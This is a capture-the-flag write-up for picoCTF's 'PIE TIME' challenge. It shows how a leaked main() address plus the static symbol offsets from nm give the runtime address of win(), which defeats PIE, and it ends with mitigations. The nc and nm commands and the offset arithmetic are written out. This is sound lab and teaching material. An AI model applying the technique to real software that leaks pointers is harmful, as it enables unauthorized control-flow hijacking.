# picoCTF 2025 — PIE TIME

- **Platform:** CyLab Security Academy (picoCTF 2025)
- **Category:** Binary Exploitation
- **Difficulty:** Easy
- **Tools Used:** `nc` (netcat), `nm`, `grep`

## 1. Challenge Overview

> *"Can you try to get the flag? Beware we have PIE!"*

We are given a compiled binary (`vuln`), its C source code (`vuln.c`), and a remote netcat instance. The goal is to redirect execution to the `win()` function to retrieve the flag while **PIE (Position Independent Executable)** is enabled.

## 2. Initial Analysis

Connecting to the remote instance prints the runtime address of `main()` and prompts for an address to jump to:

```bash
nc chatelaine.cylabacademy.net 33567
```

Each time we reconnect, the printed address of `main()` changes. This confirms that **PIE** (together with **ASLR**) is active, randomizing the binary's base address in memory on every execution.

Inspecting `vuln.c` reveals a `win()` function that reads and prints the flag, which is never called during normal execution.

## 3. Finding the Offset

Even though PIE randomizes the base address at runtime, the **relative offset** between functions inside the binary remains constant.

Using `nm` on the local `vuln` binary, we extract the static offsets of `main` and `win`:

```bash
nm vuln | grep -E " (main|win)$"
```

Output:

```text
00000000000012aa T win
000000000000134c T main
```

From these offsets:

- `main` offset: `0x134c`
- `win` offset: `0x12aa`
- Difference: `0x134c - 0x12aa = 0xa2`

Because PIE/ASLR aligns the base address to memory pages (`0x1000` / 4096 bytes), the last 3 hexadecimal digits of every symbol match its static offset. Since `main` (`0x134c`) and `win` (`0x12aa`) are on the same memory page, we can compute `win`'s runtime address either by subtracting `0xa2` from the leaked `main` address or simply replacing the last three hex digits (`34c` → `2aa`).

## 4. Exploitation

Connecting to the active instance:

```bash
nc xebec.cylabacademy.net 33960
```

The program leaked the following runtime address for `main`:

```text
0x62b50430034c
```

Calculating `win()`:

```text
0x62b50430034c - 0xa2 = 0x62b5043002aa
```

Submitting `0x62b5043002aa` redirected execution to `win()` and returned the flag:

```text
academy{*******************}
```

## 5. Key Takeaways & Mitigations

- **Why PIE failed here:** PIE and ASLR rely on keeping memory layouts unpredictable. A single **information leak** (printing `main`'s address) exposes the binary's base address (`0x62b5042ff000`) and completely defeats PIE.
- **Mitigations:**
  - Never expose raw memory pointers or internal addresses in application output, logs, or error messages.
  - Strip symbol tables from production binaries (`strip`) so function names and offsets aren't trivially readable with `nm`.
  - Combine defense-in-depth protections (PIE, Full RELRO, NX, Stack Canaries) and avoid letting user input control jump/function pointer targets.
